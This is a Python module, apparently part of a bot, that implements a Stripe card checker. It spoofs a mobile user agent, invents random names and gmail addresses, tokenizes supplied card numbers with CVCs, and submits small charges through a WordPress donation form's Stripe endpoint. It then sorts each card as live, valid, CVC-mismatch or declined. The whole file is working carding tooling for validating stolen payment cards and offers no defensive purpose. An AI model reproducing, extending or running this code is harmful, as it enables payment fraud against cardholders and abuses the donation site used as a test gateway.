import os
import random
import string
import time
from typing import Any

from ubb.func import http

UA = (
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_5 like Mac OS X) "
    "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.4 Mobile/15E148 Safari/604.1"
)


def _gateway() -> dict[str, str]:
    key = os.getenv("STRIPE_PUBLISHABLE_KEY", "").strip()
    url = os.getenv("STRIPE_CHARGE_URL", "").strip()
    if not key or not url:
        raise ValueError(
            "Set STRIPE_PUBLISHABLE_KEY and STRIPE_CHARGE_URL. "
            "The legacy breslov pk_live key in source is expired (api_key_expired)."
        )
    return {"publishable_key": key, "charge_url": url}


def _identity() -> dict[str, str]:
    letters = string.ascii_lowercase
    first = "".join(random.choice(letters) for _ in range(6))
    last = "".join(random.choice(letters) for _ in range(6))
    return {"name": f"{first}+{last}", "email": f"{first}.{last}@gmail.com"}


_CCN_ERROR_CODES = frozenset({"incorrect_cvc", "invalid_cvc"})

_CCN_TEXT_FRAGMENTS = (
    "security code",
    "incorrect_cvc",
    "invalid_cvc",
    "incorrect cvc",
    "cvc_check",
    "verification code",
)


def _charge_text_implies_ccn(text: str) -> bool:
    lowered = text.lower()
    return any(fragment in lowered for fragment in _CCN_TEXT_FRAGMENTS)


def resolve_outcome(
    charge_text: str,
    *,
    cvc_check: str | None = None,
    token_error_code: str | None = None,
) -> str:
    lowered = charge_text.lower()
    if "true" in lowered or "payment successful" in lowered:
        return "live"
    if "purchase" in lowered or "funds" in lowered:
        return "valid"
    if token_error_code in _CCN_ERROR_CODES:
        return "ccn"
    if cvc_check == "fail":
        return "ccn"
    if _charge_text_implies_ccn(charge_text):
        return "ccn"
    if "declined" in lowered:
        return "declined"
    return "declined"


def _stripe_api_error(payload: dict, fallback: str) -> str:
    if not isinstance(payload, dict):
        return fallback
    err = payload.get("error")
    if isinstance(err, dict):
        parts = [err.get("message"), err.get("code")]
        text = ": ".join(p for p in parts if p)
        if text:
            return text
    return fallback


async def check_card(number: str, month: str, year: str, cvc: str, amount: int = 1) -> dict[str, Any]:
    started = time.perf_counter()
    gateway = _gateway()
    identity = _identity()

    fingerprint = await http.post(
        "https://m.stripe.com/6",
        pdata={},
        headers={
            "user-agent": UA,
            "accept": "application/json, text/plain, */*",
            "content-type": "application/x-www-form-urlencoded",
        },
    )
    fp_body = fingerprint.json()
    if not isinstance(fp_body, dict):
        raise ValueError(f"Stripe fingerprint failed: {fingerprint.text[:200]}")
    for key in ("guid", "muid", "sid"):
        if key not in fp_body:
            raise ValueError(f"Stripe fingerprint failed: {fingerprint.text[:200]}")
    guid, muid, sid = fp_body["guid"], fp_body["muid"], fp_body["sid"]

    token_payload = {
        "guid": guid,
        "muid": muid,
        "sid": sid,
        "key": gateway["publishable_key"],
        "card[name]": identity["name"],
        "card[number]": number,
        "card[exp_month]": month,
        "card[exp_year]": year,
        "card[cvc]": cvc,
    }
    token_res = await http.post(
        "https://api.stripe.com/v1/tokens",
        pdata=token_payload,
        headers={
            "user-agent": UA,
            "content-type": "application/x-www-form-urlencoded",
            "accept": "application/json",
            "origin": "https://js.stripe.com",
            "referer": "https://js.stripe.com/",
        },
    )
    token_body = token_res.json()
    if not isinstance(token_body, dict):
        raise ValueError(f"Stripe token: {token_res.text[:300]}")
    if "id" not in token_body:
        err = token_body.get("error")
        code = err.get("code") if isinstance(err, dict) else None
        message = _stripe_api_error(token_body, token_res.text[:300])
        if code in _CCN_ERROR_CODES:
            card = err.get("card") if isinstance(err, dict) else None
            if not isinstance(card, dict):
                card = {}
            return {
                "outcome": "ccn",
                "message": message,
                "brand": card.get("brand"),
                "country": card.get("country"),
                "elapsed": round(time.perf_counter() - started, 2),
            }
        raise ValueError(f"Stripe token: {message}")

    token_id = token_body["id"]
    card = token_body.get("card") or {}
    if not isinstance(card, dict):
        card = {}
    cvc_check = card.get("cvc_check")
    if not isinstance(cvc_check, str):
        cvc_check = None

    charge_payload = {
        "action": "wp_full_stripe_payment_charge",
        "formName": "Donate",
        "fullstripe_name": identity["name"],
        "fullstripe_email": identity["email"],
        "fullstripe_custom_amount": amount,
        "stripeToken": token_id,
    }
    charge_res = await http.post(
        gateway["charge_url"],
        pdata=charge_payload,
        headers={
            "user-agent": UA,
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "accept": "application/json, text/javascript, */*; q=0.01",
        },
        cookies={"stripe_mid": muid, "stripe_sid": sid},
    )
    charge_json = None
    try:
        charge_json = charge_res.json()
        if isinstance(charge_json, dict):
            message = charge_json.get("msg", charge_res.text)
        elif charge_json is not None:
            message = f"{charge_json}"
        else:
            message = charge_res.text[:500]
    except ValueError:
        message = charge_res.text[:500]

    if charge_res.status_code >= 400:
        message = f"HTTP {charge_res.status_code}: {message}"[:500]

    classify_text = charge_res.text
    if isinstance(charge_json, dict):
        classify_text = f"{classify_text}\n{charge_json}"

    return {
        "outcome": resolve_outcome(classify_text, cvc_check=cvc_check),
        "message": message,
        "brand": card.get("brand"),
        "country": card.get("country"),
        "elapsed": round(time.perf_counter() - started, 2),
    }